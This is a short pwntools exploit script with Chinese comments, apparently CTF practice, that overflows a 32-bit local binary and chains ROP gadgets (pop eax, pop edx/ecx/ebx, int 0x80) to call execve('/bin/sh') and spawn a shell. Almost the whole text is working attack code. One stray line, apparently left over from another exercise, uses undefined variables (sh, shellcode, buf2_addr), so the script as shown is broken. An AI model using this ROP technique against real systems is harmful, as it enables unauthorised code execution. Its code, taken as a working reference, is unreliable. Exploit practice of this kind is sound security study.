from pwn import*
p=process('./1')
context(arch='i386', os='linux')

pop_edx_ecx_ebx=0x0806eb90
'''因为位32位传参所以系统调用号，即 eax 应该为 0xb
第一个参数，即 ebx 应该指向 /bin/sh 的地址，其实执行 sh 的地址也可以。
第二个参数，即 ecx 应该为 0
第三个参数，即 edx 应该为 0 但是我们调用寄存器的顺序是edx，ecx，ebx这点要注意'''
pop_eax=0x080bb196
bin_sh=0x080be408
# ROPgadget --binary rop  --string '/bin/sh' 查找bin/sh
_0x80=0x08049421

sh.sendline(shellcode.ljust(112, b'A') + p32(buf2_addr))
# 0xb 为 execve 对应的系统调用号，用eax去执行 这个一般是固定的
#int 0x80 是传统的、在 32 位（x86）系统上从用户态（User Mode）切换到内核态（Kernel Mode）以执行系统调用（System Call）的方式。
#ROPgadget --binary 文件名 --only 'int'  查找int 0x80
#最后面填的是int 0x80 的地址

payload=b'a'*0x70+p32(pop_eax)+p32(0xb)+p32(pop_edx_ecx_ebx)+p32(0)+p32(0)+p32(bin_sh)+p32(_0x80)
#payload = flat( ['A' * 112, pop_eax, 0xb, pop_edx_ecx_ebx, 0, 0, bin_sh, _0x80])

p.sendline(payload)
p.interactive()
